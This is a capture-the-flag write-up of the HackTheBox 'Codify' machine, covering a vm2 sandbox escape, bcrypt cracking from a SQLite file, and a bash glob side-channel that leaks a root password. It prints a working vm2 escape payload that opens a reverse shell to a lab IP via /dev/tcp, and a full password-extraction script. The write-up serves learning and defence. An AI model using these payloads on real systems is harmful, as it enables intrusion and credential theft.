# Codify — HackTheBox

| Field | Value |
|---|---|
| Platform | HackTheBox |
| Difficulty | Easy |
| Category | Web → Sandbox escape → Linux PE |
| Date solved | 2025-02-10 |
| Time spent | ~3h |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

I'd been reading through the vm2 CVE history during a club session — somebody had a "JS sandbox library that's published 11 sandbox-escape CVEs in 2 years" tab open as a joke, and we ended up scrolling through the list. vm2 is the Node-side library that lots of projects use to "safely" execute user-supplied JavaScript. The recurring pattern is somebody finds a new way to walk the prototype chain or trip a Proxy trap to break out of the sandbox. Codify hosts a "test your code" runner backed by vm2; I wanted to actually use one of those CVEs for real instead of reading about them.

The general lesson I expected was: sandboxes built on top of a general-purpose interpreter are extraordinarily hard to lock down. Specific lesson I expected: how Proxy / `getPrototypeOf` traps escape the wrapper.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-codify 10.10.11.239
```

```
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
3000/tcp open  http    Node.js (Express middleware)
```

Port 80 is a static landing page. Port 3000 is the interesting one — a Node.js app with a `/editor` route showing a code-editor UI for "test your JavaScript". The "About" page on port 80 helpfully discloses that the runner uses `vm2` for sandboxing. Pinned to a specific version too: `vm2@3.9.16`.

Check the vm2 version vs CVE history: `3.9.16` is vulnerable to **CVE-2023-30547** — sandbox escape via Proxy / `getPrototypeOf` trap. PoC code is published.

## Foothold — vm2 sandbox escape

A short conceptual aside on why vm2 keeps failing: vm2 wraps the V8 sandbox (which is itself fine — V8 isolates JS heaps cleanly) with a *host-language proxy layer* whose job is to mediate access between sandboxed code and host-side resources. Most vm2 escapes target that proxy layer. Specifically:

- The sandbox can construct a `Proxy` object and override its trap handlers (`getPrototypeOf`, `set`, `apply`, etc.).
- When the host-side proxy layer eventually calls a method that internally walks the prototype chain (very common — `Object.prototype.toString`, error-formatting paths, `instanceof` checks), the trap fires.
- Inside the trap, the sandboxed code runs in a context that has access to **the host's** prototype chain — and from there, `globalThis` of the host process — and from there, `require('child_process')`.

CVE-2023-30547 specifically uses an error-formatting path: throw an error inside a Proxy trap, vm2's host-side code catches it and walks the proxy's prototype chain to format the error message, that walk fires `getPrototypeOf` again — and the trap returns an attacker-chosen prototype object that has an `host_process_wrapper` property bound to a real host function. From there, just call `require('child_process').execSync('cmd')` with attacker-controlled args.

The public PoC compiled to:

```javascript
const { VM } = require("vm2");
const vm = new VM();

const code = `
  err = {};
  const handler = {
    getPrototypeOf(target) {
      (function stack() {
        new Error().stack;
        stack();
      })();
    },
  };
  const proxiedErr = new Proxy(err, handler);
  try {
    throw proxiedErr;
  } catch ({ constructor: c }) {
    c.constructor("return process")().mainModule.require("child_process").execSync("bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'");
  }
`;

console.log(vm.run(code));
```

I pasted the equivalent into the `/editor` runner on port 3000. Caught the reverse shell as user `svc`:

```
svc@codify:~$ id
uid=1001(svc) gid=1001(svc) groups=1001(svc)
```

## Lateral — sqlite hash → john

Standard post-shell enumeration. I checked `/var/www`:

```
svc@codify:/var/www$ ls -la contact/
total 32
-rw-r--r-- 1 root root  9842 Sep 13  2023 index.js
-rw-r--r-- 1 root root  4096 Sep 13  2023 tickets.db
...
```

`tickets.db` is a SQLite database — readable by `svc`. SQLite as a forgotten data-at-rest leak in node apps is a recurring theme; it's so easy to drop in as a "we don't need a real database for this" choice that people forget it sits on disk in plaintext.

```bash
sqlite3 tickets.db
sqlite> .tables
tickets   users
sqlite> select * from users;
1|joshua|$2a$12$SOtDOwNbk38JqcvB55b1HuJxQVT2OoxF1IQzqu7UgX3T.iAvUNvpy
```

bcrypt hash for `joshua`. Crack with john + rockyou:

```bash
echo '$2a$12$SOtDOwNbk38JqcvB55b1HuJxQVT2OoxF1IQzqu7UgX3T.iAvUNvpy' > j.hash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=bcrypt j.hash
```

Took ~6 minutes (bcrypt cost 12 is the slow kind on purpose). Got `<simple-rockyou-word>` as joshua's password. SSH:

```bash
ssh joshua@10.10.11.239
```

Confirmed user, `cat /home/joshua/user.txt`.

## Privilege escalation — mysql-backup.sh password leak

`sudo -l` showed:

```
joshua may run the following commands on codify:
    (root) /opt/scripts/mysql-backup.sh
```

Read the script:

```bash
cat /opt/scripts/mysql-backup.sh
```

```bash
#!/bin/bash
DB_USER="root"
DB_PASS=$(/usr/bin/cat /root/.creds)
BACKUP_DIR="/var/backups/mysql"

read -s -p "Enter MySQL password for $DB_USER: " USER_PASS
echo

if [[ $DB_PASS == $USER_PASS ]]; then
    echo "Password confirmed!"
else
    echo "Password confirmation failed!"
    exit 1
fi

# ... rest of backup logic
```

The bug is on the comparison line: `[[ $DB_PASS == $USER_PASS ]]`. Inside `[[ ... ]]`, the right-hand side of `==` is treated as a **glob pattern** if unquoted. `$USER_PASS` is unquoted. So if the user types `*` as their password, the glob matches anything — including the real `$DB_PASS` value — and the script proceeds.

But that only gets us "password confirmed" output, not the password itself. The real PE primitive is more subtle and uses a glob-match side-channel to leak the password char-by-char:

- Try `a*` — does it match? If yes, password starts with `a`. If no, it doesn't.
- Then `aa*`, `ab*`, `ac*` — find the second character.
- Iterate.

Each "match" or "no match" is observable by which output ("Password confirmed!" vs "Password confirmation failed!") the script produces. So with at most 26 (or 36, or 95) tries per character position, you reconstruct the password.

I scripted it:

```bash
#!/bin/bash
known=""
charset=$(echo {a..z} {A..Z} {0..9} | tr -d ' ')
charset="$charset!@#\$%^&*()-_=+"

while true; do
  found=""
  for c in $(echo "$charset" | grep -o .); do
    out=$(echo "${known}${c}*" | sudo /opt/scripts/mysql-backup.sh 2>&1 | head -1)
    if echo "$out" | grep -q "confirmed"; then
      found="$c"
      known="${known}${c}"
      echo "[+] known: $known"
      break
    fi
  done
  [[ -z "$found" ]] && break
done
echo "[+] final: $known"
```

After ~3 minutes the script printed the full root password. Then:

```bash
joshua@codify:~$ su -
Password: <recovered>
root@codify:~# id
uid=0(root) gid=0(root) groups=0(root)
root@codify:~# cat /root/root.txt
<flag>
```

## What I learned

**1. "Sandboxes" in general-purpose languages are a recurring 0-day source.** vm2 has had ~14 published sandbox-escape CVEs over 2021-2024 (the project was eventually deprecated in favour of `isolated-vm`, which is itself not perfect but uses real V8 isolation rather than wrapping). The pattern that keeps biting is: "we wrap user code in a Proxy; the Proxy trap eventually fires inside the host's exception path / formatter / serialiser / debugger; the trap-handler runs in host context." If a project uses vm2 in production for untrusted user code, it should be on the deprecated-list-watch.

For SOC detection: I wrote a small static-analysis grep for the KPI club lab's code review checks — alert on `require('vm2')` in package.json, escalate.

**2. Password-prompts inside sudoer'd scripts can leak via side-channels (timing, substring, glob).** Every single time I see a `read -s -p "Password:"` followed by a string-comparison inside a sudoers'd script, I now think about glob-match primitives, timing channels, and `[[ ]]` quoting bugs. Added "scripts that should never be in sudoers" doc to my Brights internal-audit reference. Specifically: scripts that prompt for any user input and then make a control-flow decision based on that input are inherently risky in a privileged context.

The boring correct fix on the script side is `[[ "$DB_PASS" == "$USER_PASS" ]]` (right-hand-side quoted to prevent glob expansion), but really, the script shouldn't be in sudoers at all — it should run as a privileged systemd service triggered by a non-privileged event.

## Things I tried that didn't work

- **Tried to brute-force SSH for joshua before john finished cracking** — hydra was making zero progress and probably going to lock the account or trip fail2ban. john was finishing within 6 minutes anyway, just had to wait.
- **Spent ~20 minutes chasing a red-herring `/admin` route on port 80** that just returned 403. Looked plausible because of the nginx config, wasn't.
- **Tried to escape vm2 with a `process.binding('spawn_sync')` payload** before realising 3.9.16 patched that specific vector. Had to read the actual CVE-2023-30547 commit to see what the current escape was.

## References

- CVE-2023-30547 advisory: GitHub security advisory, includes the canonical Proxy/getPrototypeOf PoC.
- vm2 deprecation announcement (the project's README notes the architectural shift to isolated-vm).
- HackTricks / GTFOBins for the bash glob-match-comparison side-channel pattern (look under "bash trickery" / "double-bracket comparison globs").

Easy box, three distinct lessons. The vm2 escape is the one that'll stick — sandboxes-in-the-host-language is a category I'll keep an eye on now.
